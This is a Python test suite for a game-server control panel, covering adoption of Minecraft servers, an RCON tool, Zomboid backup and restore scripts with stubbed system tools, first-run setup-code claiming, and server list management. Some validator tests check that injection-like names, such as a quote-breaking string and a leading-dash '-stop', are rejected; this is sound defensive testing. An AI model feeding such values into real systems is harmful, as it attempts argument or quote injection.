        self.assertIn("didn't match its fingerprint", self.make(mode="neoforge").stderr)

    # ---------- a server that's already there ----------

    @staticmethod
    def level_dat(path, version):
        """A world's level.dat as Minecraft writes it, with only what new_server.py reads, among things it skips."""
        def text(s):
            data = s.encode()
            return struct.pack(">H", len(data)) + data
        version_tag = b"\x08" + text("Name") + text(version) + b"\x03" + text("Id") + struct.pack(">i", 4671) + b"\x00"
        data = (b"\x0a" + text("Data") + b"\x0b" + text("Heights") + struct.pack(">i", 2) + struct.pack(">ii", 1, 2) +
                b"\x09" + text("ServerBrands") + b"\x08" + struct.pack(">i", 1) + text("fabric") +
                b"\x0a" + text("Version") + version_tag + b"\x00")
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with gzip.open(path, "wb") as f:
            f.write(b"\x0a" + text("") + data + b"\x00")

    def old_server(self, *, jars=(), files=None, version="26.4", properties="motd=Our world\nserver-port=25570\nwhite-list=true\n# a note of ours\nview-distance=12\n"):
        folder = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, folder)
        with open(f"{folder}/server.properties", "w") as f:
            f.write(properties)
        with open(f"{folder}/eula.txt", "w") as f:
            f.write("eula=true\n")
        if version:
            self.level_dat(f"{folder}/world/level.dat", version)
        for name, inside in jars:
            with zipfile.ZipFile(f"{folder}/{name}", "w") as jar:
                if inside:
                    jar.writestr("version.json", json.dumps({"id": inside, "name": inside}))
        for name, text in (files or {}).items():
            os.makedirs(os.path.dirname(f"{folder}/{name}"), exist_ok=True)
            with open(f"{folder}/{name}", "w") as f:
                f.write(text)
        return folder

    def look(self, folder):
        ran = subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/minecraft/new_server.py", "look", folder], capture_output=True, text=True)
        return json.loads(ran.stdout) if ran.returncode == 0 else ran.stderr

    def test_it_tells_what_a_server_is(self):
        fabric = self.look(self.old_server(jars=[("fabric-server-launch.jar", None), ("server.jar", "26.3")], files={"mods/lithium.jar": "", "start.sh": "java -Xmx6144M -jar fabric-server-launch.jar nogui\n"}))
        self.assertEqual({k: fabric[k] for k in ("version", "world_version", "mode", "port", "memory", "eula", "name")},
                         {"version": "26.4", "world_version": "26.4", "mode": "modded", "port": "25570", "memory": "6G", "eula": True, "name": "Our world"})
        paper = self.look(self.old_server(jars=[("paper.jar", "26.3")], files={"bukkit.yml": "", "plugins/LuckPerms.jar": ""}, version=None))
        self.assertEqual((paper["mode"], paper["version"], paper["world_version"], paper["memory"]), ("paper", "26.3", None, None))  # never started: the jar says
        self.assertEqual(self.look(self.old_server(jars=[("spigot-1.21.4.jar", None)]))["mode"], "paper")
        plain = self.look(self.old_server(jars=[("server.jar", "26.4")], properties="level-name=survival\n"))
        self.assertEqual((plain["mode"], plain["version"], plain["world"], plain["world_there"], plain["port"]), ("datapacks", "26.4", "survival", False, "25565"))
        self.assertIn("This is a Forge server", self.look(self.old_server(jars=[("forge-1.20.1-47.2.0-shim.jar", None)])))
        self.assertEqual(self.look(self.old_server(jars=[("neoforge-26.4.0.12-beta-installer.jar", None)]))["mode"], "neoforge")
        self.assertIn("no server.properties", self.look(tempfile.mkdtemp()))

    def adopt(self, folder, mode="modded", version="26.4"):
        shutil.copytree(folder, f"{self.base}/server")
        env = {"PATH": "/usr/bin:/bin", "MOJANG_META": self.web, "MOJANG_FILES": self.web, "FABRIC_META": self.web, "PAPER_API": self.web, "PAPER_FILES": self.web + "/paper", "NEOFORGE_MAVEN": self.web + "/neoforge"}
        return subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/minecraft/new_server.py", "adopt", self.base, version, mode, "6G",
                               "/usr/lib/jvm/java-25/bin/java", "25570", "25575", "minecraft", f"{self.base}/unit"], env=env, capture_output=True, text=True)

    def test_a_server_brought_in_keeps_its_world_and_gets_a_console(self):
        folder = self.old_server(jars=[("fabric-server-launch.jar", None)], files={"mods/lithium.jar": "a mod", "whitelist.json": "[]"})
        made = self.adopt(folder)
        self.assertEqual(made.returncode, 0, made.stderr)
        self.assertEqual(self.read("server/.fabric/server/26.4-server.jar", "rb"), self.jar)  # checked files for its own version
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx6G -jar fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar nogui")
        properties, password = self.read("server/server.properties"), self.read("tools/rcon.pass").strip()
        for line in ("motd=Our world", "server-port=25570", "white-list=true", "# a note of ours", "view-distance=12", "enable-rcon=true",
                     "rcon.port=25575", f"rcon.password={password}", "broadcast-rcon-to-ops=false"):
            self.assertIn(line + "\n", properties)
        self.assertEqual((self.read("server/mods/lithium.jar"), self.read("server/whitelist.json")), ("a mod", "[]"))
        with open(f"{folder}/server.properties") as f:
            self.assertNotIn("rcon", f.read())  # the folder it came from is as it was
        self.assertIn(f"DIR={self.base}/backups\n", self.read("tools/backup.sh"))
        made = subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/minecraft/new_server.py", "adopt", self.base, "26.4", "modded", "6G",
                               "/usr/lib/jvm/java-25/bin/java", "25570", "25575", "minecraft", f"{self.base}/unit"], capture_output=True, text=True)
        self.assertIn("already set up for the panel", made.stderr)  # a second time changes nothing

    def test_a_paper_server_brought_in_stays_paper(self):
        made = self.adopt(self.old_server(jars=[("paper.jar", "26.4")], files={"plugins/LuckPerms.jar": "a plugin"}), mode="paper")
        self.assertEqual(made.returncode, 0, made.stderr)
        self.assertEqual(self.read("server/paper-26.4-7.jar", "rb"), self.paper)
        self.assertEqual(self.start_command(), "/usr/lib/jvm/java-25/bin/java -Xmx6G -jar paper-26.4-7.jar nogui")
        self.assertEqual(self.read("server/plugins/LuckPerms.jar"), "a plugin")
        self.assertIn("eula=true", self.read("server/eula.txt"))

    def test_a_download_that_doesnt_match_isnt_kept(self):
        self.sha1 = "0" * 40
        made = self.make()
        self.assertNotEqual(made.returncode, 0)
        self.assertIn("didn't match its fingerprint", made.stderr)
        self.assertEqual(os.listdir(f"{self.base}/server/.fabric/server"), [])
        self.assertFalse(os.path.exists(f"{self.base}/server/server.properties"))

    def test_a_server_that_is_there_is_never_touched(self):
        os.makedirs(f"{self.base}/server/world")
        made = self.make()
        self.assertNotEqual(made.returncode, 0)
        self.assertIn("already has a server in it", made.stderr)
        self.assertEqual(os.listdir(f"{self.base}/server"), ["world"])
        self.assertEqual(os.listdir(self.base), ["server"])

    def test_the_console_tool_speaks_rcon(self):
        game = FakeGame()
        tool = f"{ROOT}/deploy/minecraft/rcon.py"
        env = {"MCRCON_HOST": "127.0.0.1", "MCRCON_PORT": str(game.rcon), "MCRCON_PASS": "rcon-secret"}
        ran = subprocess.run([sys.executable, "-I", tool, "list", "save-all flush"], env=env, capture_output=True, text=True)
        self.assertEqual((ran.returncode, ran.stdout), (0, "There are 1 players\nThere are 1 players\n"))
        self.assertEqual(game.commands, ["list", "save-all flush"])
        ran = subprocess.run([sys.executable, "-I", tool, "list"], env={**env, "MCRCON_PASS": "wrong"}, capture_output=True, text=True)
        self.assertEqual(ran.returncode, 1)
        ran = subprocess.run([sys.executable, "-I", tool, "list"], env={**env, "MCRCON_PORT": str(free_port())}, capture_output=True, text=True)
        self.assertEqual(ran.returncode, 1)


class ZomboidBackupTest(unittest.TestCase):
    """Zomboid's backup, restore and delete scripts, on a made-up /opt/zomboid with a fake systemctl and console."""

    def setUp(self):
        self.base = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.base)
        self.bin = f"{self.base}/bin"
        os.makedirs(self.bin)
        self.write("name", "zomboid\n")
        self.write("rcon.pass", "rcon-secret\n")
        self.world("map_1.bin", "first")
        self.write("data/Logs/server.txt", "log")
        self.write("data/backups/theirs.zip", "zomboid's own")
        self.write("state", "active\n")
        self.write("fired", "n/a\n")
        # systemctl: is-active reads "state", stop and start change it, and every call is noted in "ran"
        self.tool("systemctl", f"""echo "$*" >> {self.base}/ran
case "$1" in
  is-active) [ "$(cat {self.base}/state)" = active ];;
  show) cat {self.base}/fired;;
  stop) echo inactive > {self.base}/state;;
  start) echo active > {self.base}/state;;
esac""")
        self.tool("logger", f'shift 2; echo "$*" >> {self.base}/logged')
        self.tool("sleep", "true")
        self.game = FakeGame()

    def write(self, name, text):
        os.makedirs(os.path.dirname(f"{self.base}/{name}"), exist_ok=True)
        with open(f"{self.base}/{name}", "w") as f:
            f.write(text)

    def read(self, name):
        with open(f"{self.base}/{name}") as f:
            return f.read()

    def world(self, name, text):
        self.write(f"data/Saves/Multiplayer/zomboid/{name}", text)
        self.write("data/db/zomboid.db", "players")

    def tool(self, name, body):
        self.write(f"bin/{name}", "#!/bin/bash\n" + body + "\n")
        os.chmod(f"{self.bin}/{name}", 0o755)

    def run_script(self, *args, env=None):
        return subprocess.run(["bash", *args], capture_output=True, text=True, env={
            "PATH": f"{self.bin}:/usr/bin:/bin", "PZ_BASE": self.base, "PZ_RCON": f"{ROOT}/deploy/minecraft/rcon.py",
            "PZ_RCON_PORT": str(self.game.rcon), **(env or {})})

    def backup(self):
        ran = self.run_script(f"{ROOT}/deploy/zomboid/zomboid-backup.sh")
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        return sorted(n for n in os.listdir(f"{self.base}/backups") if n.endswith(".tar.gz"))

    def test_a_backup_has_the_world_and_nothing_else(self):
        names = self.backup()
        self.assertEqual(len(names), 1)
        self.assertIn('servermsg "The world is being backed up."', self.game.commands)
        self.assertIn("save", self.game.commands)
        with tarfile.open(f"{self.base}/backups/{names[0]}") as tar:
            inside = tar.getnames()
        self.assertIn("data/Saves/Multiplayer/zomboid/map_1.bin", inside)
        self.assertIn("data/db/zomboid.db", inside)
        self.assertFalse([n for n in inside if n.startswith(("data/Logs/", "data/backups/"))], inside)
        self.assertIn(f"OK: {names[0]}", self.read("logged"))
        listed = subprocess.run(["bash", f"{ROOT}/deploy/list-backups.sh", f"{self.base}/backups"], capture_output=True, text=True).stdout
        self.assertRegex(listed, rf"^{re.escape(names[0])} \d+\n$")

    def test_noon_and_midnight_skip_a_world_that_was_off_and_unchanged(self):
        self.write("state", "inactive\n")
        first = self.backup()
        self.write("fired", time.strftime("%a %Y-%m-%d %H:%M:%S %Z\n"))  # the timer just started it
        os.utime(f"{self.base}/backups/{first[0]}.sha256", (time.time() + 5, time.time() + 5))
        self.assertEqual(self.backup(), first)
        self.assertIn("Skipped: Zomboid was off", self.read("logged"))
        self.assertEqual(self.game.commands, [])  # it didn't bother the console
        self.write("fired", "n/a\n")  # "back up now" always makes one
        os.rename(f"{self.base}/backups/{first[0]}", f"{self.base}/backups/server-2000-01-01-00-00.tar.gz")
        os.rename(f"{self.base}/backups/{first[0]}.sha256", f"{self.base}/backups/server-2000-01-01-00-00.tar.gz.sha256")
        self.assertEqual(len(self.backup()), 2)

    def test_a_restore_counts_down_swaps_the_world_and_starts_it_again(self):
        name = self.backup()[0]
        self.world("map_1.bin", "later")
        self.game.commands.clear()
        ran = self.run_script(f"{ROOT}/deploy/zomboid/zomboid-restore.sh", name[7:-7])
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(self.read("data/Saves/Multiplayer/zomboid/map_1.bin"), "first")
        aside = [n for n in os.listdir(self.base) if n.startswith("data-before-restore-")]
        self.assertEqual(len(aside), 1)
        self.assertEqual(self.read(f"{aside[0]}/Saves/Multiplayer/zomboid/map_1.bin"), "later")
        self.assertEqual([c for c in self.game.commands if c.startswith("servermsg")],
                         [f'servermsg "Going back to an earlier backup in {n} seconds."' for n in (30, 20, 10, 5)])
        ran_lines = self.read("ran").splitlines()
        self.assertLess(ran_lines.index("stop zomboid.service"), ran_lines.index("start zomboid.service"))
        self.assertEqual(self.read("state"), "active\n")
        self.assertFalse([n for n in os.listdir(self.base) if n.startswith(".restore-")])

    def test_the_monthly_test_takes_the_newest_and_changes_nothing(self):
        check = lambda: self.run_script(f"{ROOT}/deploy/zomboid/zomboid-restore.sh", "--check", "newest")  # noqa: E731
        self.write("backups/.lock", "")
        ran = check()
        self.assertEqual((ran.returncode, ran.stdout), (0, "There's no backup to test yet.\n"))
        name = self.backup()[0]
        shutil.copy(f"{self.base}/backups/{name}", f"{self.base}/backups/server-2000-01-01-00-00.tar.gz")
        self.write("backups/server-2000-01-01-00-00.tar.gz.sha256", "not this one")
        ran = check()
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertIn(f"OK: {name} is intact", ran.stdout)
        self.assertNotIn("stop zomboid.service", self.read("ran") if os.path.exists(f"{self.base}/ran") else "")
        self.write(f"backups/{name}", "broken")
        ran = check()
        self.assertEqual((ran.returncode, f"ERROR: {name} didn't pass its test" in ran.stdout), (1, True), ran.stdout)

    def test_a_backup_without_this_world_changes_nothing(self):
        name = self.backup()[0]
        self.write("name", "another\n")
        ran = self.run_script(f"{ROOT}/deploy/zomboid/zomboid-restore.sh", name[7:-7])
        self.assertNotEqual(ran.returncode, 0)
        self.assertIn("There's no world called another in it", ran.stdout)
        self.assertNotIn("stop zomboid.service", self.read("ran"))
        self.assertEqual(self.read("data/Saves/Multiplayer/zomboid/map_1.bin"), "first")
        self.assertFalse([n for n in os.listdir(self.base) if n.startswith((".restore-", "data-before-restore-"))])

    def test_another_server_only_touches_its_own(self):
        two = {"PZ_ID": "zomboid2", "PZ_TAG": "-zomboid2"}
        self.write("name", "zomboid2\n")
        self.write("data/Saves/Multiplayer/zomboid2/map_1.bin", "first")
        self.write("data/db/zomboid2.db", "players")
        self.tool("logger", f'echo "$*" >> {self.base}/logged')
        self.assertEqual(self.run_script(f"{ROOT}/deploy/zomboid/zomboid-backup.sh", env=two).returncode, 0)
        self.assertIn("-t pz-backup-zomboid2 OK: ", self.read("logged"))
        name, = (n for n in os.listdir(f"{self.base}/backups") if n.endswith(".tar.gz"))
        self.write("data/Saves/Multiplayer/zomboid2/map_1.bin", "later")
        ran = self.run_script(f"{ROOT}/deploy/zomboid/zomboid-restore.sh", name[7:-7], env=two)
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(self.read("data/Saves/Multiplayer/zomboid2/map_1.bin"), "first")
        self.assertIn("stop zomboid2.service", self.read("ran"))
        self.assertNotRegex(self.read("ran") + self.read("logged"), r"\bzomboid[.-]|pz-backup ")

    def test_delete_uses_minecrafts_script_and_keeps_the_last_one(self):
        name = self.backup()[0]
        delete = lambda: self.run_script(f"{ROOT}/deploy/mc-delete.sh", name[7:-7], env={"MC_BASE": self.base})
        self.assertIn("is the only backup left", delete().stdout)
        shutil.copy(f"{self.base}/backups/{name}", f"{self.base}/backups/server-2000-01-01-00-00.tar.gz")
        shutil.copy(f"{self.base}/backups/{name}.sha256", f"{self.base}/backups/server-2000-01-01-00-00.tar.gz.sha256")
        self.assertEqual(delete().returncode, 0)
        self.assertFalse(os.path.exists(f"{self.base}/backups/{name}"))


class FirstRunTest(unittest.TestCase):
    """A new panel, claimed on its first-run page with the one-time code from install.sh."""
    more_env = {}

    def settings(self, config):
        pass

    def setUp(self):
        PanelTest.setUp(self)
        self.stop()
        os.unlink(os.path.join(self.dir, "password"))
        self.put("setup-code", "ABCD-EFGH-JKMN\n")
        self.env["CLASSYPANEL_SETUP"] = os.path.join(self.dir, "setup-code")
        self.launch()

    def test_the_owner_claims_it_with_the_code(self):
        self.assertEqual(self.ask("/api/setup"), (200, {"open": True, "passkey": False}))
        self.assertEqual(self.ask("/api/state")[0], 401)
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"})[0], 409)  # nothing to sign in to yet
        self.assertEqual(self.ask("/api/setup", {"code": "abcd efgh jkmn", "password": "short"})[0], 400)
        status, _ = self.ask("/api/setup", {"code": "abcd efgh jkmn", "password": "a long new password"})
        self.assertEqual(status, 200)
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertIn("HttpOnly; SameSite=Strict", self.headers["Set-Cookie"])
        self.assertEqual(self.ask("/api/state")[0], 200)  # signed in straight away
        self.assertEqual(os.stat(os.path.join(self.dir, "owner-password")).st_mode & 0o777, 0o600)
        self.assertEqual(self.ask("/api/setup"), (200, {"open": False, "passkey": False}))
        # It can't be claimed again, not even with the right code.
        self.assertEqual(self.ask("/api/setup", {"code": "ABCD-EFGH-JKMN", "password": "someone else's password"})[0], 409)
        self.cookie = ""
        self.assertEqual(self.ask("/api/login", {"password": "a long new password"})[0], 200)
        self.assertEqual(self.ask("/api/login", {"password": "someone else's password"})[0], 403)

    def test_a_wrong_code_claims_nothing_and_is_slowed_down(self):
        for _ in range(5):
            self.assertEqual(self.ask("/api/setup", {"code": "ABCD-EFGH-JKMX", "password": "a long new password"})[0], 403)
        self.assertEqual(self.ask("/api/setup", {"code": "ABCD-EFGH-JKMN", "password": "a long new password"})[0], 429)
        self.assertFalse(os.path.exists(os.path.join(self.dir, "owner-password")))
        self.assertEqual(self.ask("/api/setup"), (200, {"open": True, "passkey": False}))

    def test_changing_it_here_after_that(self):
        self.ask("/api/setup", {"code": "ABCD-EFGH-JKMN", "password": "a long new password"})
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(self.ask("/api/password", {"old": "a long new password", "new": "an even longer one"})[0], 200)
        self.cookie = self.headers["Set-Cookie"].split(";")[0]
        self.assertEqual(self.ask("/api/state")[0], 200)

    def test_a_password_set_in_the_terminal_goes_first(self):
        salt = b"0" * 16
        self.put("password", f"{salt.hex()} {panel.hash_password('correct horse', salt).hex()}")
        self.assertEqual(self.ask("/api/setup"), (200, {"open": False, "passkey": False}))
        self.assertEqual(self.ask("/api/setup", {"code": "ABCD-EFGH-JKMN", "password": "a long new password"})[0], 409)
        self.sign_in()

    def test_the_page_has_the_first_run_form(self):
        status, page = self.ask("/")
        self.assertEqual(status, 200)
        for part in (b'id="setupForm"', b'id="setupCode"', b'autocomplete="new-password"'):
            self.assertIn(part, page)


for _name in ("launch", "stop", "put", "calls", "ask", "sign_in"):
    setattr(FirstRunTest, _name, getattr(PanelTest, _name))


class ServerRowTest(unittest.TestCase):
    """The owner picks which servers the panel shows, their order and their names. Hiding one only takes it out of view."""
    more_env = {}

    def settings(self, config):
        mine = config["servers"][0]
        config["servers"] = [{**mine, "id": "zomboid", "tab": "zomboid", "name": "knoxtown", "unit": "zomboid.service"}, mine]

    def tabs(self):
        return [s["id"] for s in self.ask("/api/state")[1]["servers"]]

    def test_by_name_until_it_is_moved(self):
        self.sign_in()
        self.assertEqual(self.tabs(), ["minecraft", "zomboid"])
        status, answer = self.ask("/api/servers", {"order": ["zomboid", "minecraft"]})
        self.assertEqual((status, answer["sorted"], [g["id"] for g in answer["servers"]]), (200, False, ["zomboid", "minecraft"]))
        self.assertEqual((self.tabs(), self.ask("/api/state")[1]["id"]), (["zomboid", "minecraft"], "zomboid"))
        self.stop()
        self.launch()
        self.assertEqual(self.tabs(), ["zomboid", "minecraft"])  # it's kept
        self.assertTrue(self.ask("/api/servers", {"order": None})[1]["sorted"])
        self.assertEqual(self.tabs(), ["minecraft", "zomboid"])

    def test_hiding_only_takes_it_out_of_view(self):
        self.sign_in()
        status, answer = self.ask("/api/servers", {"hidden": ["minecraft"]})
        self.assertEqual((status, [(g["id"], g["hidden"]) for g in answer["servers"]]), (200, [("minecraft", True), ("zomboid", False)]))
        self.assertEqual(answer["servers"][1]["status"], self.ask("/api/state?server=zomboid")[1]["status"])  # the same as its own page says
        self.assertEqual((self.tabs(), self.ask("/api/state")[1]["id"]), (["zomboid"], "zomboid"))
        self.assertEqual([(s["id"], s["hidden"]) for s in self.ask("/api/about")[1]["servers"]], [("minecraft", True), ("zomboid", False)])
        self.assertEqual(self.ask("/api/state?server=minecraft")[1]["id"], "minecraft")  # an app that asks for it still gets it
        self.assertEqual(self.ask("/api/servers", {"hidden": ["minecraft", "zomboid"]})[0], 409)
        for bad in ({"hidden": ["nope"]}, {"hidden": "zomboid"}, {"order": ["zomboid", "zomboid"]}, {"order": [1]}):
            self.assertEqual(self.ask("/api/servers", bad)[0], 400, bad)
        self.assertEqual(self.tabs(), ["zomboid"])
        self.ask("/api/servers", {"hidden": []})
        self.assertEqual(self.tabs(), ["minecraft", "zomboid"])
        self.assertFalse([call for call in self.calls() if "stop" in call])

    def test_removing_keeps_everything(self):
        self.sign_in()
        gone = lambda answer: [g["id"] for g in answer["servers"] if g["removed"]]
        on = {s["id"]: s["on"] for s in self.ask("/api/servers", {})[1]["servers"]}
        self.assertTrue(on["minecraft"])
        self.assertEqual(self.ask("/api/servers", {"removed": ["minecraft"]})[0], 409)  # it's on
        self.assertEqual(self.tabs(), ["minecraft", "zomboid"])
        self.assertFalse(on["zomboid"])
        status, answer = self.ask("/api/servers", {"removed": ["zomboid"]})
        self.assertEqual((status, gone(answer), self.tabs()), (200, ["zomboid"], ["minecraft"]))
        self.assertEqual(self.ask("/api/servers", {"hidden": ["minecraft"]})[0], 409)  # the last one stays
        for bad in (["nope"], "zomboid", ["zomboid", "zomboid"]):
            self.assertEqual(self.ask("/api/servers", {"removed": bad})[0], 400, bad)
        self.ask("/api/servers", {"order": ["zomboid", "minecraft"]})
        self.stop()
        self.launch()
        self.assertEqual((gone(self.ask("/api/servers", {})[1]), self.tabs()), (["zomboid"], ["minecraft"]))  # it's kept, also by the other changes
        self.assertEqual(self.ask("/api/state?server=zomboid")[1]["id"], "zomboid")
        self.assertEqual(gone(self.ask("/api/servers", {"removed": []})[1]), [])
        self.assertEqual(self.tabs(), ["zomboid", "minecraft"])
        self.assertFalse([call for call in self.calls() if "stop" in call or "disable" in call])

    def test_a_name_of_its_own(self):
        self.sign_in()
        self.assertEqual(self.ask("/api/servers", {"id": "zomboid", "name": "  Muldraugh   nights "})[0], 200)
        state = self.ask("/api/state?server=zomboid")[1]
        self.assertEqual((state["name"], [(s["tab"], s["game"]) for s in state["servers"]]), ("Muldraugh nights", [("minecraft", "minecraft"), ("Muldraugh nights", "minecraft")]))
        for bad in ("a\"b", "x" * 25, "§cred", "-stop", 5):
            self.assertEqual(self.ask("/api/servers", {"id": "zomboid", "name": bad})[0], 400, bad)
        self.assertEqual(self.ask("/api/servers", {"id": "nope", "name": "x"})[0], 400)
        self.assertEqual(self.ask("/api/servers", {"id": "zomboid", "name": "Minecraft"})[0], 409)
        self.stop()
        self.launch()
        self.assertEqual(self.ask("/api/state?server=zomboid")[1]["name"], "Muldraugh nights")
        self.ask("/api/servers", {"id": "zomboid", "name": ""})
        self.assertEqual(self.ask("/api/state?server=zomboid")[1]["name"], "knoxtown")

    def test_only_the_owner_changes_it(self):
        self.sign_in()
        code, _ = HelpersTest.invite(self)
        helper = HelpersTest.join(self, code)[1]
        self.assertEqual(HelpersTest.as_(self, helper, "/api/servers", {"hidden": ["zomboid"]})[0], 403)
        self.ask("/api/servers", {"hidden": ["zomboid"]})
        self.assertEqual([s["id"] for s in HelpersTest.as_(self, helper, "/api/state")[1]["servers"]], ["minecraft"])
        self.assertNotIn("trouble", HelpersTest.as_(self, helper, "/api/state")[1]["servers"][0])  # only the owner has that menu

    def test_another_one_next_to_the_first(self):
        self.sign_in()
        look = self.ask("/api/servers", {})[1]
        self.assertEqual((look["another"], look["added"]), (["minecraft", "zomboid"], None))
        for bad in ("terraria", "minecraft2", 5, None, ["minecraft"]):
            self.assertEqual(self.ask("/api/servers", {"add": bad})[0], 400, bad)
        status, answer = self.ask("/api/servers", {"add": "minecraft"})
        self.assertEqual((status, answer["added"], answer["another"], [s["id"] for s in answer["servers"] if s["draft"]]), (200, "minecraft2", [], ["minecraft2"]))
        self.assertEqual(self.ask("/api/servers", {"add": "minecraft"})[1]["added"], "minecraft2")  # one at a time
        self.stop()
        self.launch()
        self.assertEqual(self.tabs(), ["minecraft", "zomboid", "minecraft2"])  # it's kept, at the end
        state = self.ask("/api/state?server=minecraft2")[1]
        self.assertEqual((state["installed"], state["name"], state["can"], state["building"]["draft"], state["building"]["game"]), (False, "minecraft 2", [], True, "minecraft"))
        self.assertEqual(set(state["building"]["room"]), {"most", "fits", "others"})
        self.assertIn("--id minecraft2 --adopt", state["building"]["adopt"])
        # Building it: the answers say which one, and only its own service starts.
        good = {"version": "latest", "mode": "paper", "memory": 1, "eula": True, "name": "friday  night"}
        for bad in ({"name": "a\"b"}, {"name": 5}, {"memory": 64}, {"eula": False}):
            self.assertEqual(self.ask("/api/minecraft2/build", {**good, **bad})[0], 400, bad)
        self.assertEqual(self.ask("/api/minecraft2/build", {**good, "name": "Zomboid"})[0], 409)
        self.assertFalse(os.path.exists(f"{self.dir}/build.json"))
        self.assertEqual(self.ask("/api/minecraft2/build", good), (200, {"ok": True}))
        with open(f"{self.dir}/build.json") as f:
            self.assertEqual(json.load(f), {"version": "latest", "mode": "paper", "memory": "1G", "eula": True, "hours": "0,12", "id": "minecraft2", "name": "friday night"})
        self.assertIn("start classypanel-build@minecraft2.service", self.calls()[-1])
        self.assertEqual(self.ask("/api/state?server=minecraft2")[1]["name"], "friday night")
        # Never mind: its page is gone, and nothing of it is left for the next one.
        status, answer = self.ask("/api/servers", {"removed": ["minecraft2"]})
        self.assertEqual((status, answer["another"], self.tabs()), (200, ["minecraft", "zomboid"], ["minecraft", "zomboid"]))
        self.assertTrue(answer["sorted"])
        self.assertEqual(self.ask("/api/state?server=minecraft2")[0], 404)
        with open(f"{self.dir}/row.json") as f:
            self.assertNotIn("minecraft2", f.read())
        self.assertEqual(self.ask("/api/servers", {"add": "minecraft"})[1]["added"], "minecraft2")
        self.assertEqual(self.ask("/api/state?server=minecraft2")[1]["name"], "minecraft 2")

    def test_another_zomboid(self):
        self.env.update({"CLASSYPANEL_SERVERS": f"{self.dir}/opt", "CLASSYPANEL_UNFINISHED": f"{self.dir}/unfinished-"})
        self.stop()
        self.launch()
        self.sign_in()
        os.makedirs(f"{self.dir}/opt/zomboid2")  # what an earlier one left behind
        self.assertEqual(self.ask("/api/servers", {"add": "zomboid"})[1]["added"], "zomboid3")
        self.assertEqual(self.ask("/api/servers", {"add": "minecraft"})[1]["added"], "zomboid3")  # one at a time
        self.assertEqual(self.ask("/api/servers", {"removed": ["zomboid3"]})[0], 200)
        self.put("unfinished-zomboid2", "")  # unless that was a download that stopped halfway
        self.assertEqual(self.ask("/api/servers", {"add": "zomboid"})[1]["added"], "zomboid2")
        state = self.ask("/api/state?server=zomboid2")[1]
        self.assertEqual((state["name"], state["can"], state["building"]["draft"], state["building"]["game"], state["building"]["adopt"]), ("zomboid 2", [], True, "zomboid", None))
        self.assertIn("steampowered.com", state["building"]["eula"])
        self.assertLessEqual(state["building"]["room"]["fits"], state["building"]["room"]["most"])
        good = {"memory": 2, "eula": True, "name": "knox  nights"}
        for bad in ({"name": "a\"b"}, {"memory": 1}, {"memory": 64}, {"eula": False}):
            self.assertEqual(self.ask("/api/zomboid2/build", {**good, **bad})[0], 400, bad)
        self.assertEqual(self.ask("/api/zomboid2/build", good), (200, {"ok": True}))
        with open(f"{self.dir}/build-zomboid.json") as f:
            self.assertEqual(json.load(f), {"memory": "2", "terms": True, "hours": "0,12", "id": "zomboid2", "name": "knox nights"})
        self.assertIn("start classypanel-build-zomboid@zomboid2.service", self.calls()[-1])

    def test_one_that_was_built_and_taken_out_does_not_come_back(self):
        self.sign_in()
        self.ask("/api/servers", {"add": "minecraft"})
        self.ask("/api/servers", {"id": "minecraft2", "name": "friday"})
        self.stop()
        with open(f"{self.dir}/config") as f:
            before = f.read()
        config = json.loads(before)
        config["servers"].append({**config["servers"][1], "id": "minecraft2", "tab": "friday", "name": "friday", "unit": "minecraft2.service"})
        for now, tabs in ((json.dumps(config), ["minecraft", "zomboid", "minecraft2"]), (before, ["minecraft", "zomboid"])):
            self.put("config", now)
            self.launch()
            self.assertEqual(self.tabs(), tabs)
            self.stop()
        self.launch()
        self.assertEqual(self.ask("/api/servers", {"add": "minecraft"})[1]["added"], "minecraft2")
        self.assertEqual(self.ask("/api/state?server=minecraft2")[1]["name"], "minecraft 2")

    def test_deleting_one(self):
        self.env["CLASSYPANEL_TRASH"] = f"{self.dir}/trash.json"
        self.stop()
        with open(f"{self.dir}/config") as f:
            without = f.read()
        config = json.loads(without)
        config["servers"].append({**config["servers"][1], "id": "minecraft2", "tab": "friday", "name": "friday", "unit": "minecraft2.service"})
        self.put("config", json.dumps(config))
        off = lambda name, state="inactive", more="": self.put(f"show-{name}.service", f"Id={name}.service\nActiveState={state}\n{more}")  # noqa: E731
        self.launch()
        self.sign_in()
        look = self.ask("/api/servers", {})[1]
        self.assertEqual(({s["id"]: s["deletes"] for s in look["servers"]}, look["trash"], look["busy"], look["trouble"]), ({"minecraft": False, "zomboid": False, "minecraft2": True}, [], None, {}))
        self.ask("/api/servers", {"id": "minecraft2", "name": "Sky  Block"})
        wish = {"delete": "minecraft2", "name": " sky block "}
        for bad in ({"delete": "minecraft", "name": "minecraft"}, {"delete": "zomboid", "name": "zomboid"}, {"delete": "minecraft2"}, {**wish, "name": "sky"}, {**wish, "name": "friday"}, {"delete": ["minecraft2"], "name": "x"},
                    {"restore": "minecraft2"}, {"empty": True}, {"delete": "minecraft3", "name": "minecraft 3"}):
            self.assertEqual(self.ask("/api/servers", bad)[0], 400, bad)
        off("minecraft2", "active")
        self.assertEqual(self.ask("/api/servers", wish)[0], 409)
        off("minecraft2")
        self.put("show-classypanel-trash@delete-minecraft2.service", "Id=classypanel-trash@delete-minecraft2.service\nActiveState=activating\n")
        status, answer = self.ask("/api/servers", wish)
        self.assertEqual((status, "in the middle" in answer["error"]), (409, True))
        self.assertEqual(self.ask("/api/servers", {})[1]["busy"], {"do": "delete", "id": "minecraft2"})
        off("classypanel-trash@delete-minecraft2")
        code, _ = HelpersTest.invite(self)
        helper = HelpersTest.join(self, code)[1]
        self.assertEqual(HelpersTest.as_(self, helper, "/api/servers", wish)[0], 403)
        self.assertFalse([call for call in self.calls() if "trash" in call and "start" in call])
